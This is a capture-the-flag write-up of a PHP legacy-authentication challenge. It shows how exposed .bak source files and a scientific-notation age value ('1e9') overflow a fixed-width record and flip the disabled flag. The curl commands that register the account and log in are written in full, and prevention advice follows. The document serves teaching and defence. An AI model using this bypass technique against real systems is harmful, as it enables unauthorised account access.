# Elf and Safety — Technical Write-up

## Challenge overview

Elf and Safety is a legacy-authentication challenge. New workshop applicants are stored as disabled users and cannot normally reach the employee dashboard. The intended solution combines information disclosure with a fixed-width record parsing flaw.

In archived request examples, `$TARGET` represents the challenge origin used during the event. The final flag value is intentionally omitted.

## 1. Initial enumeration

Browsing the site shows a North Pole recruitment portal with registration and login forms. Registering an ordinary account with an age such as `25` succeeds, but the site says the application is awaiting approval. Attempting to log in returns the same pending-approval message.

The standard discovery file contains an interesting entry:

```bash
curl $TARGET/robots.txt
```

```text
User-agent: *
Disallow: /maintenance/
```

Visiting `/maintenance/` reveals an old change log. That log links to the November 2024 authentication refresh archive at:

```text
/maintenance/archive/2024-11-auth-refresh/
```

The archive exposes non-executing `.bak` copies of the registration and authentication implementation. These can be viewed directly, for example:

```bash
curl $TARGET/maintenance/archive/2024-11-auth-refresh/InputValidator.php.bak
curl $TARGET/maintenance/archive/2024-11-auth-refresh/UserRecord.php.bak
curl $TARGET/maintenance/archive/2024-11-auth-refresh/UserStore.php.bak
curl $TARGET/maintenance/archive/2024-11-auth-refresh/AuthService.php.bak
```

The backup does not contain the flag or the live records file. It accurately mirrors the relevant live PHP code.

## 2. Understanding the record format

`UserRecord.php.bak` shows that records are written in this order:

| Field | Width | Offsets |
|---|---:|---:|
| Username | 30 | 0–29 |
| MD5 password hash | 32 | 30–61 |
| Age | minimum 3 | begins at 62 |
| Disabled marker | 1 | expected at 65 |

For a normal age, the record is exactly 66 characters. An age of `25` is stored as `025`, followed by `1` to mark the new account disabled.

The important detail is that `str_pad()` provides a **minimum** width. It does not truncate values that are already longer than the requested width.

`UserStore.php.bak` shows that the reader does not locate fields using delimiters. It always extracts the status byte with:

```php
substr($line, 65, 1)
```

Only the character `1` is treated as disabled.

## 3. Finding the validation mismatch

`InputValidator.php.bak` validates the raw age string before canonicalisation:

- the raw input must be numeric;
- it must be at most three characters long;
- its integer value must be at least 10.

The HTML form advertises a maximum of 999, but that client-side restriction is not a security boundary. PHP's `is_numeric()` accepts scientific notation. The three-character string `1e9` passes the raw length test and converts to the integer `1000000000`.

When serialised, the beginning of the malicious record is structurally equivalent to:

```text
[30-byte username][32-byte hash]10000000001
                                      ^
                         actual disabled marker
```

Offset 65 is the fourth character of `1000000000`, which is `0`. The reader therefore constructs the account with `disabled = false`, even though registration appended a real disabled marker at the end.

This is a canonicalisation and representation mismatch: validation reasons about one representation, storage writes another, and parsing assumes a fixed layout that storage failed to enforce.

## 4. Registering the crafted account

The forms use CSRF protection, so first obtain a session cookie and token. This shell sequence extracts the registration token and submits the crafted value:

```bash
BASE=$TARGET
curl -s -c /tmp/elf-cookies.txt "$BASE/register.php" > /tmp/register.html
TOKEN=$(sed -n 's/.*name="csrf_token" value="\([^"]*\)".*/\1/p' /tmp/register.html)
curl -i -b /tmp/elf-cookies.txt -c /tmp/elf-cookies.txt \
  -d "csrf_token=$TOKEN" \
  -d 'username=snowdrift' \
  -d 'password=WinterWorkshop!47' \
  -d 'confirm_password=WinterWorkshop!47' \
  -d 'age=1e9' \
  "$BASE/register.php"
```

Registration still displays the generic pending-approval message. That response is intentional and does not disclose the account's parsed status.

## 5. Logging in and obtaining the flag

Fetch a login token using the same cookie jar, then authenticate with the crafted account:

```bash
curl -s -b /tmp/elf-cookies.txt -c /tmp/elf-cookies.txt "$BASE/login.php" > /tmp/login.html
TOKEN=$(sed -n 's/.*name="csrf_token" value="\([^"]*\)".*/\1/p' /tmp/login.html)
curl -i -b /tmp/elf-cookies.txt -c /tmp/elf-cookies.txt \
  -d "csrf_token=$TOKEN" \
  -d 'username=snowdrift' \
  -d 'password=WinterWorkshop!47' \
  "$BASE/login.php"
```

The response redirects to `/dashboard.php`. Following that redirect while retaining the session displays the protected employee portal:

```bash
curl -s -b /tmp/elf-cookies.txt "$BASE/dashboard.php"
```

The confidential workshop access code is the challenge flag. Its literal value is intentionally omitted:

```text
[flag value intentionally omitted]
```

## Why the vulnerabilities exist

The source disclosure exists because a pre-maintenance copy was placed beneath the public document root with an extension PHP does not execute. `robots.txt` is not access control and makes the forgotten area easier to discover.

The authentication flaw exists because the application validates the length of the pre-conversion input, permits alternate numeric notation, and assumes padding will constrain the post-conversion value. The reader then trusts absolute offsets without enforcing the complete record length or structure.

## Production prevention

In a production system:

- Keep source, archives, and maintenance artefacts outside the document root and deny access at the web-server layer.
- Never treat `robots.txt` as a security control.
- Parse and canonicalise input before validating it, then validate the canonical value against the business range.
- Enforce exact field widths when serialising, and reject malformed records when reading.
- Prefer a structured storage format or database over hand-rolled fixed-width authentication records.
- Use `password_hash()` and `password_verify()` rather than MD5 for passwords.
- Store approval state as a strongly typed field and authorise access from trusted server-side state.
